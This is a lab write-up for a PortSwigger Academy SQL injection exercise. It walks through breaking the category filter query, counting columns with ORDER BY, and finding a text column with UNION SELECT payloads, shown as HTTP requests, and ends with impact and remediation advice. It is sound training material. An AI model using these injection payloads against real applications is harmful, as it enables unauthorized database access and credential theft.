# Lab: SQL injection UNION attack, finding a column containing text
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-finding-columns-with-a-useful-data-type/sql-injection/union-attacks/lab-find-column-containing-text)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection


---

## Lab Description
The application contains an SQL injection vulnerability in its product category filter. When a user selects a category, the backend executes an SQL query to retrieve items without validating input or using Parameterized Queries. The objective is to perform an SQL injection UNION attack to identify a column that is compatible with string data.

---

## 1. Analysis
- **Vulnerable Parameter:** `category` (GET `/filter?category=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'Gifts' ...;
  ```
- **Detection:**
  - Sending a single quote (`'`) breaks the query syntax and triggers an HTTP `500 Internal Server Error`.
  - Appending a comment sequence (`'-- -`) neutralizes the remainder of the query and returns an HTTP `200 OK`, confirming that the input is concatenated directly into the SQL query without proper sanitization.

---

## 2. Exploitation

### Step 1: Breaking the query structure
- **Request:**
  ```http
  GET /filter?category=C' HTTP/2
  ```
- **Result:** The server returns `500 Internal Server Error`, confirming an unhandled SQL syntax error caused by the unbalanced single quote.

![Step 1](images/step1.png)

### Step 2: Neutralizing the query with SQL comments
- **Request:**
  ```http
  GET /filter?category=C'+--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`. The comment characters successfully discarded the rest of the original query, confirming we have control over the SQL execution flow.

![Step 2](images/step2.png)

### Step 3: Injecting ORDER BY payloads to determine the number of columns
- **Payload:** `C'+ORDER+BY+1--+-` (incrementing 1, 2, 3, ...)
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' ORDER BY 1 -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+ORDER+BY+1--+- HTTP/2
  ```
- **Result:** The `ORDER BY` clause sorts results by the specified column index. Testing incrementally, payloads with `ORDER BY 1`, `ORDER BY 2`, and `ORDER BY 3` all returned `200 OK`. However, `ORDER BY 4` returned `500 Internal Server Error` (out of range). This confirms that the original query returns exactly **3 columns**.

![Step 3](images/step3.png)

### Step 4: Probing for a text-compatible column
Since Step 3 confirmed that the original query returns 3 columns, we test each column position with the target string `'GUlD7J'` while keeping the remaining columns as `NULL` to determine which column accepts string data:

#### 4.1. Testing column 1
- **Payload:** `C'+UNION+SELECT+'GUlD7J',null,null--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+'GUlD7J',null,null--+- HTTP/2
  ```
- **Result:** The server responds with `500 Internal Server Error`, indicating that column 1 does not hold string data.

![Step 4.1](images/step4_1.png)

#### 4.2. Testing column 2 (Final Payload)
- **Payload:** `C'+UNION+SELECT+null,'GUlD7J',null--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+null,'GUlD7J',null--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and renders `'GUlD7J'` on the page. The lab is solved.

![Step 4.2](images/step4_2.png)

---

## 3. Impact
- **Data Exfiltration Channel:** Identifying a text-compatible column allows an attacker to reflect arbitrary database records (such as credentials, system configuration, or user data) directly into the web application's HTTP response.
- **Privilege Escalation Risk:** Exfiltration of database contents through this column can expose sensitive administrative credentials, leading to account takeover and broader compromise.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries instead of string concatenation to ensure user input is always treated strictly as literal data, never as executable SQL commands.
- **Input Validation:** Enforce an allow-list on the `category` parameter to accept only valid, pre-defined values before processing the query.
